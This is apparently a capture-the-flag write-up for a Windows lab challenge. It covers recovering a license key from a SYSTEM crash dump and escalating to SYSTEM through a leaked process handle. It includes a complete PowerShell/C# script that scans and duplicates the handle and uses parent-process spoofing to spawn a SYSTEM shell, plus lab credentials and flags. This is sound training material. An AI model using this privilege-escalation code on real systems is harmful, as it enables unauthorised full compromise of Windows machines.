
# 🩺 Advent of Cyber 2026 — SQ4: Hand-Me-Down

**Category:** Windows Reverse Engineering / Privilege Escalation  
**Difficulty:** Medium  
**Points:** 60  
**Target IP:** `10.48.151.143` (Target Machine)

---

## 📖 Overview

TBL-JUMP-01 is an admin jumpbox running a discontinued contractor's "device-health monitoring software."

The local Administrator password is unknown, but we are provided with standard user credentials (`testuser`).

Our goal is to reverse-engineer the monitoring agent, find its license key (User Flag), and abuse its flawed architecture to obtain SYSTEM privileges (Root Flag).

### Credentials Provided

| Field | Value |
| :--- | :--- |
| Username | `testuser` |
| Password | `Timberline2026!` |

---

## 🩻 Part 1: Recovering the User Flag (License Key)

### Step 1: Locate the Crash Dump

We are logged in as a standard user. Since the challenge hints at the contractor leaving in a hurry, and the software is a monitoring agent, we should look at application data.

Navigate to the following directory:

```cmd
C:\ProgramData\Timberline Systems\Device Health\
```

Inside, you will see a `crashdumps` folder.

A SYSTEM service (`svchost.exe`) crashed previously, leaving behind a full memory dump.

Copy this dump to your Desktop so you can read it:

```cmd
cd crashdumps
copy "svchost.exe.<PID>.dmp" "%USERPROFILE%\Desktop\"
```

### Step 2: Extract the License Key from Memory

Because the `svchost.exe` service ran as SYSTEM, its Process Environment Block (PEB) contains sensitive environment variables, including the software's license key.

You can extract this using a tool like Sysinternals Strings (or move it to your AttackBox and use Linux `strings`).

Run the following in PowerShell or CMD:

```cmd
strings64.exe -el "%USERPROFILE%\Desktop\svchost.exe.<PID>.dmp" | findstr "TDHA_LICENCE_KEY"
```

> **Note:** `-el` is crucial here as Windows stores strings in UTF-16 Little Endian format.

<badge color="success">User Flag</badge>

```text
THM{cr4sh_dump5_n3v3r_f0rg3t}
```

---

## 🔺 Part 2: Reverse Engineering & Triggering Support Mode

### Step 1: The "Debug Switch"

While the core service DLL (`TimberlineHealthCore.dll`) is locked down by ACLs, reversing the memory dump reveals an interesting logic flaw:

The service constantly checks for the existence of a specific log file to determine if it should enter "Support/Debug Mode."

Because the logs folder has weak permissions, our standard `testuser` can create this file:

**PowerShell:**

```powershell
New-Item "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log" -Force
```

### Step 2: Spot the Leaked Handle

Wait a few seconds.

The SYSTEM service detects `TDHADEBUG.log` and immediately relaunches the user-facing tray application (`TimberlineHealthTray.exe`) with the `/debug` flag.

**The Vulnerability:**

When spawning the tray process, the SYSTEM service left handle inheritance enabled and passed along a Full Control handle to its own `svchost.exe` process.

Open System Informer (located in `C:\Tools\SystemInformer\amd64\`).

1. Find the newly restarted `TimberlineHealthTray.exe` process.
2. Check the command line to ensure it has `/debug`.
3. Right-click → Properties → Handles tab.
4. Uncheck **Hide unnamed handles**.
5. Look for a handle with the following properties:

| Property | Value |
| :--- | :--- |
| Type | `Process` |
| Name | `svchost.exe` |
| Granted Access | Full Control (`0x1fffff`) |

---

## 💻 Part 3: Escalation to SYSTEM (Root Flag)

Because the tray process runs as a standard user and lacks `SeImpersonatePrivilege`, standard token stealing (like Potato attacks) won't work.

Instead, we use **Parent Process Spoofing**.

Using the leaked `svchost.exe` handle, we can tell Windows to create a new `cmd.exe` and designate `svchost.exe` as its parent.

Windows will assign the SYSTEM token to the newly created `cmd.exe` through the privileged parent process.

### The Exploit Script

Run this PowerShell script as `testuser`.

It uses C# (via `Add-Type`) to copy the handle (`DuplicateHandle`) and spawn the new process (`CreateProcess` with `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`).

**PowerShell:**

```powershell
Add-Type -TypeDefinition @"
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

public class HandleSpoof {
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(uint processAccess, bool bInheritHandle, int processId);

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool DuplicateHandle(IntPtr hSourceProcessHandle, IntPtr hSourceHandle, IntPtr hTargetProcessHandle, out IntPtr lpTargetHandle, uint dwDesiredAccess, [MarshalAs(UnmanagedType.Bool)] bool bInheritHandle, uint dwOptions);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool InitializeProcThreadAttributeList(IntPtr lpAttributeList, int dwAttributeCount, int dwFlags, ref IntPtr lpSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool UpdateProcThreadAttribute(IntPtr lpAttributeList, uint dwFlags, IntPtr Attribute, IntPtr lpValue, IntPtr cbSize, IntPtr lpPreviousValue, IntPtr lpReturnSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CreateProcess(string lpApplicationName, string lpCommandLine, IntPtr lpProcessAttributes, IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory, ref STARTUPINFOEX lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFOEX {
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFO {
        public int cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public int dwX;
        public int dwY;
        public int dwXSize;
        public int dwYSize;
        public int dwXCountChars;
        public int dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput;
        public IntPtr hStdOutput;
        public IntPtr hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }

    public static void Exploit(int trayPid) {
        IntPtr hTray = OpenProcess(0x0040, false, trayPid); // PROCESS_DUP_HANDLE
        if (hTray == IntPtr.Zero) {
            Console.WriteLine("[-] Failed to open tray process.");
            return;
        }

        IntPtr hSvchost = IntPtr.Zero;

        // Loop through handles to find the inherited SYSTEM handle
        for (int i = 4; i < 0x10000; i += 4) {
            IntPtr dupHandle;

            if (DuplicateHandle(
                hTray,
                (IntPtr)i,
                Process.GetCurrentProcess().Handle,
                out dupHandle,
                0x1000 | 0x0002,
                false,
                2
            )) {
                hSvchost = dupHandle;
                break;
            }
        }

        if (hSvchost == IntPtr.Zero) {
            Console.WriteLine("[-] Failed to find or duplicate SYSTEM handle.");
            return;
        }

        Console.WriteLine("[+] Successfully duplicated SYSTEM handle!");

        STARTUPINFOEX si = new STARTUPINFOEX();
        si.StartupInfo.cb = Marshal.SizeOf(si);
        si.StartupInfo.lpDesktop = "";

        IntPtr lpSize = IntPtr.Zero;
        InitializeProcThreadAttributeList(
            IntPtr.Zero, 1, 0, ref lpSize
        );

        si.lpAttributeList = Marshal.AllocHGlobal(lpSize);

        InitializeProcThreadAttributeList(
            si.lpAttributeList, 1, 0, ref lpSize
        );

        IntPtr lpValue = Marshal.AllocHGlobal(IntPtr.Size);
        Marshal.WriteIntPtr(lpValue, hSvchost);

        // PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
        UpdateProcThreadAttribute(
            si.lpAttributeList,
            0,
            (IntPtr)0x00020000,
            lpValue,
            (IntPtr)IntPtr.Size,
            IntPtr.Zero,
            IntPtr.Zero
        );

        PROCESS_INFORMATION pi;

        bool created = CreateProcess(
            null,
            "cmd.exe",
            IntPtr.Zero,
            IntPtr.Zero,
            false,
            0x00080000,
            IntPtr.Zero,
            null,
            ref si,
            out pi
        );

        if (created) {
            Console.WriteLine("[+] SYSTEM shell spawned successfully!");
        } else {
            Console.WriteLine(
                "[-] CreateProcess failed. Error: " +
                Marshal.GetLastWin32Error()
            );
        }
    }
}
"@

# Automatically find the PID of the tray process in /debug mode
$tray = Get-CimInstance Win32_Process -Filter "Name = 'TimberlineHealthTray.exe'" |
    Where-Object { $_.CommandLine -match '/debug' } |
    Select-Object -First 1

if (-not $tray) {
    Write-Host "[-] Could not find TimberlineHealthTray.exe running in /debug mode." -ForegroundColor Red
} else {
    Write-Host "[+] Found debug tray process with PID: $($tray.ProcessId)" -ForegroundColor Green
    [HandleSpoof]::Exploit($tray.ProcessId)
}
```

---

### Catch the Root Flag

A new `cmd.exe` window will pop up.

Verify your access:

```cmd
whoami
```

**Expected Output:**

```text
nt authority\system
```

Finally, read the Administrator's flag:

```cmd
type C:\Users\Administrator\Desktop\flag.txt
```

<badge color="success">Root Flag</badge>

```text
THM{4_d00r_k3pt_0p3n_f0r_y}
```

---

## 🧠 Key Takeaways

### 1. Memory Dumps are a Goldmine

Sensitive data like license keys, plaintext credentials, and API tokens often float around in a process's PEB.

### 2. File Existence as a Switch

Never rely on the existence of a file in a low-privileged directory to toggle privileged internal states.

### 3. Handle Leaks are Dangerous

When a SYSTEM service creates a user-mode process, it must explicitly strip inherited handles.

Leaving a Full Control handle to a SYSTEM process allows a standard user to completely compromise the system.

### 4. Parent Process Spoofing

A highly effective technique when a token steal fails.

If you have `PROCESS_CREATE_PROCESS` on a SYSTEM process, you can create children that inherit that process's token.

---

## 🎯 Final Takeaway

A privileged Windows service can become a path to complete system compromise when it mishandles memory, filesystem permissions, and process handles.

**The fundamental lesson: Protect sensitive memory, enforce strict filesystem ACLs, and never leak privileged process handles into untrusted user processes.**
